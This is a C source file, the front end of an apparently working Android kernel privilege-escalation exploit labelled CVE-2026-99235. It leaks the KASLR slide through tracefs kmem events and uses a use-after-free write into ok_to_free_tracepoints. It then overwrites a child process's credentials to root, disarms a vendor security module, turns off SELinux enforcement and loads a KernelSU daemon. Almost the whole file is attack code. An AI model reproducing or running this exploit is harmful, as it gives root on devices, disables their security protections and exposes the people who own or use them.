/*
 * CVE-2026-99235 - histogram-native front end.
 *
 * Modes:
 *   probe   read-only readiness check
 *   leak    KASLR slide only (kmem ring via prepare_creds call site, no UAF)
 *   write   UAF bootstrap: one verified write into ok_to_free_tracepoints
 *   run     full chain: worker cred patch, vr.ko disarm, selinux window,
 *           manager's ksud late-load (safemode optional)
 */
#include "histogram.h"

unsigned long long g_slide;
static unsigned char *g_raw;
static size_t g_raw_cap;
static int g_cpu = 0;
static int g_safemode;

static int build_profile_check(void)
{
    struct utsname u;

    if (uname(&u) != 0)
        return -1;
    if (!strstr(u.release, TARGET_PROFILE)) {
        wlog("[!] kernel %s does not match profile %s\n", u.release, TARGET_PROFILE);
        return -1;
    }
    if ((long)sysconf(_SC_PAGESIZE) != 4096) {
        wlog("[!] page size is not 4 KiB\n");
        return -1;
    }
    return 0;
}

static int calibrate(void)
{
    unsigned long long cred = 0;

    if (leak_slide(&g_slide, &cred) != 0)
        return -1;
    if ((g_slide & (KASLR_ALIGN - 1)) != 0) {
        wlog("[!] slide %#llx is not 2 MiB aligned\n", g_slide);
        return -1;
    }
    wlog("[+] slide=%#llx cred=%#llx\n", g_slide, cred);
    return 0;
}

static int probe(void)
{
    struct utsname u;
    int fail = 0;
    char ctx[128] = "?";
    int raw_ok = 0;

    printf("histogram-native %s probe\n\n", TARGET_PROFILE);
    if (uname(&u) == 0)
        printf("  kernel    : %s\n  machine   : %s\n", u.release, u.machine);
    printf("  uid/euid  : %d/%d\n", (int)getuid(), (int)geteuid());
    if (rd_file("/proc/self/attr/current", ctx, sizeof(ctx)) == 0)
        ctx[strcspn(ctx, "\r\n")] = 0;
    printf("  selinux   : %s\n", ctx);
    if (!strstr(ctx, "shell"))
        fail++;
    {
        int events = access(TRACE "/events/kmem", F_OK) == 0;
        int rss = access(RSS, W_OK) == 0;
        int power = access(POW, W_OK) == 0;
        int syn = access(SYN, W_OK) == 0;
        int tr = access(TRACEF, R_OK) == 0;
        int on = access(TON, W_OK) == 0;

        for (int c = 0; c < 8; c++) {
            char path[128];

            snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", c);
            if (access(path, R_OK) == 0)
                raw_ok++;
        }
        printf("  tracefs   : kmem=%d rss=%d power=%d syn=%d trace=%d on=%d pipe=%d/8\n",
               events, rss, power, syn, tr, on, raw_ok);
        if (!events || !rss || !power || !syn || !tr || !on || raw_ok < 8)
            fail++;
    }
    printf("  ring      : %ld KB\n", rd_num(TRACE "/buffer_size_kb"));
    printf("  panic_oops: %ld\n", rd_num("/proc/sys/kernel/panic_on_oops"));
    printf("  manager   : pkg=%d ksud=%d\n",
           access("/data/local/tmp/su_manager_pkg", R_OK) == 0,
           access("/data/local/tmp/ksud_path", R_OK) == 0);
    printf("  profile   : %s\n", TARGET_PROFILE);
    printf("\n[result] %s\n", fail ? "NOT READY" : "READY (environment)");
    return fail ? 1 : 0;
}

/* The child that receives the patched cred (mode "wait"), same protocol as
 * wacom-native / timer-native: hello on fd 4, block on fd 3, heartbeat +
 * report on fd 4, then run the manager's ksud late-load. */
static int wait_main(void)
{
    int hello = CHILD_HELLO;
    struct child_report rep;
    int safemode;
    char ch;
    char hb = (char)0x48; /* 'H' */
    ssize_t w;

    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    safemode = (ch == 'S');
    do
        w = write(4, &hb, sizeof(hb));
    while (w < 0 && errno == EINTR);
    if (w != (ssize_t)sizeof(hb))
        wlog("[!] child heartbeat write failed ret=%zd errno=%d\n", w, errno);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)getuid();
    rep.euid = (int)geteuid();
    wlog("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);
    if (write(4, &rep, sizeof(rep)) != sizeof(rep))
        wlog("[!] child report write failed errno=%d\n", errno);
    close(4);
    if (rep.euid != 0) {
        wlog("[!] child euid is not 0; cred patch did not land\n");
        _exit(3);
    }
    if (rep.uid != 0)
        wlog("[!] child real uid is %d (a uid store was lost); not repairing\n",
             rep.uid);
    if (safemode)
        safemode_disable();
    {
        int enforce = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);

        if (enforce >= 0) {
            (void)write(enforce, "0", 1);
            close(enforce);
        }
    }
    return ksu_late_load() == 0 ? 0 : 4;
}

static int mode_leak(void)
{
    int rc;

    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] tracefs: cannot enable kmem events\n");
        ring_restore();
        return 1;
    }
    rc = calibrate();
    trace_disable_kmem();
    ring_restore();
    return rc ? 1 : 0;
}

/* UAF bootstrap: one verified 8-byte write into ok_to_free_tracepoints.  It
 * must be the first write of every boot so release_probes() parks our fake
 * probe array instead of kfree()ing the skb that holds it. */
static int mode_write(void)
{
    int rc;

    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] tracefs: cannot enable kmem events\n");
        ring_restore();
        return 1;
    }
    if (calibrate() != 0) {
        trace_disable_kmem();
        ring_restore();
        return 1;
    }
    trace_disable_kmem();
    if (cve_leftover_check() != 0) {
        ring_restore();
        return 1;
    }
    if (cve_prepare() != 0) {
        ring_restore();
        return 1;
    }
    (void)kfast_try_enable();
    wlog("[hist] write: arming ok_to_free_tracepoints with one UAF write\n");
    rc = hist_arm_oktf(g_slide);
    if (rc == 0) {
        /* H2 is gone after the fire; the synthetic event is no longer used. */
        (void)wr_file(SYN, "!cc_99235");
        wlog("[+] write: UAF bootstrap complete (ok_to_free_tracepoints cleared)\n");
    } else {
        wlog("[!] write: UAF bootstrap failed\n");
    }
    kread_cleanup();
    ring_restore();
    return rc ? 1 : 0;
}

static int mode_run(void)
{
    pid_t child = -1;
    int go_w = -1, st_r = -1;
    unsigned long long cred = 0, task = 0;
    int rc = 1;

    if (access("/data/local/tmp/su_manager_pkg", R_OK) != 0 ||
        access("/data/local/tmp/ksud_path", R_OK) != 0) {
        wlog("[!] manager files missing; select a root manager and run again\n");
        return 1;
    }
    if (ksu_write_script() != 0) {
        wlog("[!] cannot write /data/local/tmp/ksu_stage.sh\n");
        return 1;
    }
    ring_grow(4096);
    if (trace_enable() != 0) {
        wlog("[!] tracefs: cannot enable kmem events\n");
        ring_restore();
        ksu_cleanup();
        return 1;
    }
    if (calibrate() != 0) {
        trace_disable_kmem();
        ring_restore();
        ksu_cleanup();
        return 1;
    }
    if (cve_leftover_check() != 0) {
        trace_disable_kmem();
        ring_restore();
        ksu_cleanup();
        return 1;
    }
    if (discover_cred(g_cpu, g_raw, g_raw_cap, &child, &go_w, &st_r,
                      &cred, &task) != 0) {
        wlog("[!] cred discovery failed\n");
        trace_disable_kmem();
        ring_restore();
        ksu_cleanup();
        return 1;
    }
    trace_disable_kmem();
    if (!task) {
        wlog("[!] child task not leaked; not patching\n");
        goto out;
    }
    if (cve_prepare() != 0)
        goto out;
    (void)kfast_try_enable();
    {
        /* One run per boot: the first write of a session clears this flag and
         * a previous write/run already consumed the clean boot state. */
        unsigned long long oktf = 0;

        if (kread64(SYM_OK_TO_FREE + g_slide, &oktf) != 0) {
            wlog("[!] cannot read ok_to_free_tracepoints\n");
            goto out;
        }
        if ((oktf & 0xff) == 0) {
            wlog("[!] ok_to_free_tracepoints already 0 this boot;\n");
            wlog("[!] hard reboot before another run\n");
            goto out;
        }
    }

    wlog("[hist] cred=%#llx task=%#llx; starting UAF writes\n", cred, task);
    {
        /* Read-only: fail before the first kernel write if the worker cred
         * references cannot be copied into the fake cred. */
        struct cred_refs cref;

        if (read_cred_refs(cred, &cref) != 0) {
            wlog("[!] cannot read worker cred references; not writing\n");
            goto out;
        }
        if (hist_arm_oktf(g_slide) != 0) {
            wlog("[!] arm failed; aborting\n");
            goto out;
        }
        if (vr_disarm(task, g_slide) != 0) {
            wlog("[!] vr disarm failed; aborting\n");
            goto out;
        }
        if (install_fake_cred(task, &cref) != 0) {
            wlog("[!] cred patch failed; aborting\n");
            goto out;
        }
    }
    if (selinux_window_store(g_slide) != 0) {
        wlog("[!] selinux window failed; aborting\n");
        goto out;
    }

    wlog("[+] waking child for ksud late-load (safemode=%d)\n", g_safemode);
    if (write(go_w, g_safemode ? "S" : "A", 1) != 1)
        wlog("[!] wake write failed errno=%d\n", errno);
    close(go_w);
    go_w = -1;

    /* Read heartbeat and child report before waiting: the child's own
     * getuid()/geteuid() is the authoritative cred-store verification. */
    {
        struct pollfd pf = { .fd = st_r, .events = POLLIN };
        char hb = 0;
        ssize_t hn = 0;
        struct child_report rep;
        ssize_t got = 0;
        long deadline = now_ms() + 30000;

        while (hn != 1 && now_ms() < deadline) {
            int pr = poll(&pf, 1, 200);

            if (pr < 0) {
                if (errno == EINTR)
                    continue;
                break;
            }
            if (pr == 0)
                continue;
            hn = read(st_r, &hb, 1);
            if (hn == 0)
                break;
        }
        if (hn == 1)
            wlog("[+] child heartbeat: wake received\n");
        else
            wlog("[!] no child heartbeat (pipe %s)\n", hn == 0 ? "closed" : "open");
        memset(&rep, 0, sizeof(rep));
        while (hn == 1 && got < (ssize_t)sizeof(rep) && now_ms() < deadline) {
            int pr = poll(&pf, 1, 500);
            ssize_t rn;

            if (pr < 0) {
                if (errno == EINTR)
                    continue;
                break;
            }
            if (pr == 0)
                continue;
            rn = read(st_r, (char *)&rep + got, sizeof(rep) - got);
            if (rn <= 0)
                break;
            got += rn;
        }
        close(st_r);
        st_r = -1;
        if (got == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
            wlog("[+] child report uid=%d euid=%d\n", rep.uid, rep.euid);
            if (rep.uid != 0)
                wlog("[!] a uid store was lost (uid=%d); this run cannot root\n",
                     rep.uid);
            if (rep.euid != 0)
                wlog("[!] child did not reach euid 0\n");
        } else {
            wlog("[!] child report missing (got=%zd/%zu)\n", got, sizeof(rep));
        }
    }
    {
        int st = 0;

        if (waitpid(child, &st, 0) > 0) {
            if (WIFSIGNALED(st))
                wlog("[!] child killed by signal %d\n", WTERMSIG(st));
            else
                wlog("[+] child exit=%d\n", WEXITSTATUS(st));
        }
        child = -1;
    }
    {
        char e[8] = "";

        if (rd_file("/sys/fs/selinux/enforce", e, sizeof(e)) == 0 &&
            e[0] == '1')
            wlog("[+] selinux: Enforcing\n");
        else if (wr_file("/sys/fs/selinux/enforce", "1\n") == 0)
            wlog("[+] selinux: Enforcing restored\n");
        else
            wlog("[!] selinux: still permissive; reboot before the next run\n");
    }
    rc = 0;

out:
    if (child > 0) {
        if (go_w >= 0)
            close(go_w);
        if (st_r >= 0)
            close(st_r);
        kill(child, SIGKILL);
        waitpid(child, NULL, 0);
    }
    kread_cleanup();
    ksu_cleanup();
    ring_restore();
    return rc;
}

int main(int argc, char **argv)
{
    const char *mode = argc > 1 ? argv[1] : "probe";

    setvbuf(stdout, NULL, _IONBF, 0);
    signal(SIGPIPE, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGHUP, SIG_IGN);

    g_completion_path = getenv("HISTOGRAM_COMPLETION_PATH");
    if (!g_completion_path || !*g_completion_path)
        g_completion_path = getenv("WACOM99491_COMPLETION_PATH");
    if (!g_completion_path || !*g_completion_path)
        g_completion_path = getenv("TIMERZ9_COMPLETION_PATH");
    if (g_completion_path && *g_completion_path)
        atexit(finish_run);
    else
        g_completion_path = NULL;

    if (!strcmp(mode, "--help") || !strcmp(mode, "-h") || !strcmp(mode, "help")) {
        printf("usage: %s [probe|leak|write|run|build] [safemode] [--quiet]\n",
               argv[0]);
        printf("  run [safemode]   full chain: cred patch, vr.ko disarm, selinux window, ksud late-load\n");
        return 0;
    }
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--cpu") && i + 1 < argc)
            g_cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--quiet"))
            g_verbose = 0;
        else if (!strcmp(argv[i], "safemode"))
            g_safemode = 1;
    }

    /* The child needs no buffer and no profile gate. */
    if (!strcmp(mode, "wait"))
        return wait_main();

    if (!strcmp(mode, "build")) {
        /* Plain lines: the app's payload staging probe matches lines that
         * start with the backend name (same shape as timer-native). */
        printf("histogram build %s\n", TARGET_BUILD_TAG);
        printf("histogram profile %s\n", TARGET_PROFILE);
        fflush(stdout);
        return 0;
    }
    g_raw_cap = 16u << 20;
    g_raw = malloc(g_raw_cap);
    if (!g_raw) {
        fprintf(stderr, "out of memory\n");
        return 1;
    }
    cve_shared_init();
    if (!strcmp(mode, "probe")) {
        int rc = probe();

        free(g_raw);
        return rc;
    }
    if (build_profile_check() != 0) {
        free(g_raw);
        return 2;
    }
    if (!strcmp(mode, "leak")) {
        int rc = mode_leak();

        free(g_raw);
        return rc;
    }
    if (!strcmp(mode, "write")) {
        int rc = mode_write();

        free(g_raw);
        return rc;
    }
    if (!strcmp(mode, "run")) {
        int rc = mode_run();

        free(g_raw);
        return rc;
    }

    wlog("[!] unknown mode %s\n", mode);
    free(g_raw);
    return 1;
}
